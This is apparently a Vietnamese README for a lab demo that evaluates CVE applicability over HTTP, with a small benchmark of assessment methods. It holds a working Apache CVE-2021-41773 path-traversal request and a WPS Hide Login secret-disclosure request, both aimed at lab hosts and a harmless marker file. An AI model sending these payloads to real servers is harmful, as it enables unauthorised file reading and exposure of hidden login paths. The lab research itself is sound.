# Demo live — truy cập web lab qua URL ingress

Mục tiêu: trình diễn "đánh giá CVE cho web qua HTTP" bằng chính lab đã dựng, từ máy này (WSL/workspace).

## Topology (loopback + tunnel)
```
browser/curl (WSL) ── Host header case-<t>.lab.test ──► 127.0.0.1:18080 (tunnel) ──► labtest 127.0.0.1:80 (nginx route theo Host) ──► backend loopback 18830/18831/19032/19033/19034
```

## 1. Mở tunnel (chỉ cần 1 lần; tự rớt khi phiên kết thúc)
```bash
sshpass -p '<labtest-pass>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o ExitOnForwardFailure=yes -N -f -L 18080:127.0.0.1:80 labtest@192.168.153.141
```
Kiểm tra: `ss -tln | grep :18080` → phải thấy `127.0.0.1:18080`.

## 2. Truy cập bằng curl (dùng `--resolve`, không cần sửa /etc/hosts)
```bash
curl -sS --resolve case-5tm.lab.test:18080:127.0.0.1 http://case-5tm.lab.test:18080/
```

## 3. Truy cập bằng browser
- **chromium trong WSL** (không cần root, không sửa hosts):
  ```bash
  chromium --host-resolver-rules="MAP case-5tm.lab.test 127.0.0.1, MAP case-s7h.lab.test 127.0.0.1" \
    http://case-5tm.lab.test:18080/
  ```
- **Chrome/Edge trên Windows**: thêm dòng vào `C:\Windows\System32\drivers\etc\hosts`
  `127.0.0.1 case-5tm.lab.test case-s7h.lab.test ...` (WSL2 localhost-forwarding cho phép Windows chạm 127.0.0.1:18080).

## 4. Hai demo đã sẵn sàng (đều đang chạy)

### Demo A — CVE-2021-41773 (Apache path traversal) — "wow", trực quan
3 ca cùng CVE, khác build/config:

| hostname | build/config | kết quả traversal `/cgi-bin/.%2e/lab-marker.txt` |
|---|---|---|
| case-5tm | 2.4.49 **weakened** (Require all granted) | **200 `RQ-C1-LAB-MARKER`** (Applicable) |
| case-83w | 2.4.49 **default** (Require all denied) | **403** (NA — config chặn) |
| case-76a | 2.4.51 **patched** | **404** (NA — đã vá) |

```bash
# version (recon)
curl -sS -D - -o /dev/null --resolve case-5tm.lab.test:18080:127.0.0.1 http://case-5tm.lab.test:18080/ | grep -i '^server'
# marker traversal (payload tối thiểu, vô hại — chỉ đọc file marker, không CGI)
curl -sS --path-as-is --resolve case-5tm.lab.test:18080:127.0.0.1 \
  'http://case-5tm.lab.test:18080/cgi-bin/.%2e/lab-marker.txt'
```

### Demo B — CVE-2021-24917 (WPS Hide Login) — WordPress, disclosure qua redirect
| hostname | plugin | tín hiệu |
|---|---|---|
| case-s7h | 1.9 (vuln) | readme `Stable tag: 1.9`; `/wp-admin/options.php`+Referer → `Location …?rqsecret…&reauth=1` |
| case-scm | 1.9.1 (fixed) | readme `1.9.1`; cùng request → `Location …?404` |

```bash
curl -sS --resolve case-s7h.lab.test:18080:127.0.0.1 \
  http://case-s7h.lab.test:18080/wp-content/plugins/wps-hide-login/readme.txt | grep -m1 'Stable tag'
curl -sS -o /dev/null -D - -H 'Referer: http://case-s7h.lab.test:18080/x' \
  --resolve case-s7h.lab.test:18080:127.0.0.1 http://case-s7h.lab.test:18080/wp-admin/options.php | grep -i '^location'
```

## 5. Chạy toàn bộ bằng script
```bash
bash demo/demo.sh            # chạy cả hai demo + kiểm tunnel
bash demo/demo.sh 41773      # chỉ demo A
bash demo/demo.sh 24917      # chỉ demo B
```

## 6. Firefox (WSL)
Firefox cần hostname resolve về `127.0.0.1` (không có `--host-resolver-rules` như Chromium). Thêm 1 lần vào `/etc/hosts` (cần sudo, tự gõ):
```bash
sudo sh -c 'printf "127.0.0.1 case-5tm.lab.test case-83w.lab.test case-76a.lab.test case-s7h.lab.test case-scm.lab.test\n" >> /etc/hosts'
firefox http://case-5tm.lab.test:18080/
```

## 7. Chạy 6 phương pháp v1 (offline, dữ liệu đóng băng)
```bash
# Cách 1 — đọc kết quả đã freeze cho 1 ca (tức thì):
python3 demo/6methods.py CVE-2024-10924__9_1_1_1_2fa_off
python3 demo/6methods.py CVE-2021-41773__default_249

# Cách 2 — chạy lại 6 phương pháp trên 65 ca (offline, có gate hash):
cd experiments/methods
python3 harness.py load
python3 harness.py benchmark --run-benchmark   # ghi output/benchmark/{predictions,metrics}.json
```
Ca giàu đối chiếu nhất: **CVE-2024-10924__9_1_1_1_2fa_off** (cpe/advisory/patch=Applicable sai, advisory_observed/fusion=NA đúng, nuclei=Unknown). Clone của nó (`armu-b5n`, `armu-8xm`) đang STOP — mở lại nếu muốn xem live:
```bash
sshpass -p '<pass>' ssh labtest@192.168.153.141 'docker start armu-b5n armu-8xm'
```
